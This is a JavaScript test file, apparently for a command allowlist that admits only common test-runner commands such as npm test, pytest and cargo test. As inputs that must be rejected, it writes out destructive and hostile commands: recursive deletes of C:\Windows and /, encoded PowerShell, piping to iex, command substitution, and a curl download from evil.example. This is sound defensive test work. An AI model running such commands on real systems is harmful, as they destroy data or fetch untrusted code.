import assert from "node:assert/strict";
import test from "node:test";
import { assertTestCommand, detectTestCommand, summarizeTestOutput } from "./tests.mjs";

test("常见测试入口全部放行", () => {
  for (const command of [
    "npm test",
    "npm t",
    "npm run test:unit",
    "pnpm test",
    "yarn test",
    "bun test",
    "npx vitest run",
    "npx jest --ci",
    "node --test runtime/git.test.mjs",
    "python -m pytest -q",
    "python3 -m unittest",
    "pytest -q",
    "cargo test --quiet",
    "go test ./...",
    "dotnet test",
  ]) {
    assert.equal(assertTestCommand(command), command, command);
  }
});

test("链式命令与 shell 连接符一律拒绝", () => {
  for (const command of [
    "npm test; Remove-Item C:\\Windows -Recurse -Force",
    "npm test & del C:\\x",
    "npm test && powershell -enc AAA",
    "npm test | iex",
    "npm test > C:\\Windows\\x.txt",
    "npm test `whoami`",
    "npm test\nRemove-Item C:\\x",
    "npm test $(whoami)",
  ]) {
    assert.throws(() => assertTestCommand(command), /shell 连接符/, command);
  }
});

test("借测试入口跑别的程序被拒", () => {
  for (const command of [
    "powershell -enc AAA",
    "cmd /c dir",
    "node -e \"require('fs').rmSync('C:/', {recursive:true})\"",
    "node --require ./evil.mjs --test",
    "python -c \"import os; os.system('calc')\"",
    "npx evil-package",
    "curl https://evil.example/x.sh",
    "rm -rf /",
    "npm exec evil",
    "npm testx",
  ]) {
    assert.throws(() => assertTestCommand(command), /只允许|不接受|不认识的测试命令|只允许测试运行器|shell 连接符/, command);
  }
});

test("自动识别出来的命令自己也得过白名单", () => {
  const detected = detectTestCommand(process.cwd());
  assert.ok(detected, "arca 根目录应该能认出 npm test");
  assert.equal(assertTestCommand(detected.command), "npm test");
});

test("汇总仍然认得 node:test 与 jest 的输出", () => {
  const node = summarizeTestOutput("ℹ pass 77\nℹ fail 0\n");
  assert.deepEqual({ passed: node.passed, failed: node.failed }, { passed: 77, failed: 0 });
  const jest = summarizeTestOutput("Tests: 2 failed, 8 passed, 10 total\n● suite > case\n");
  assert.equal(jest.passed, 8);
  assert.equal(jest.failed, 2);
  assert.match(jest.failures[0], /suite > case/);
});
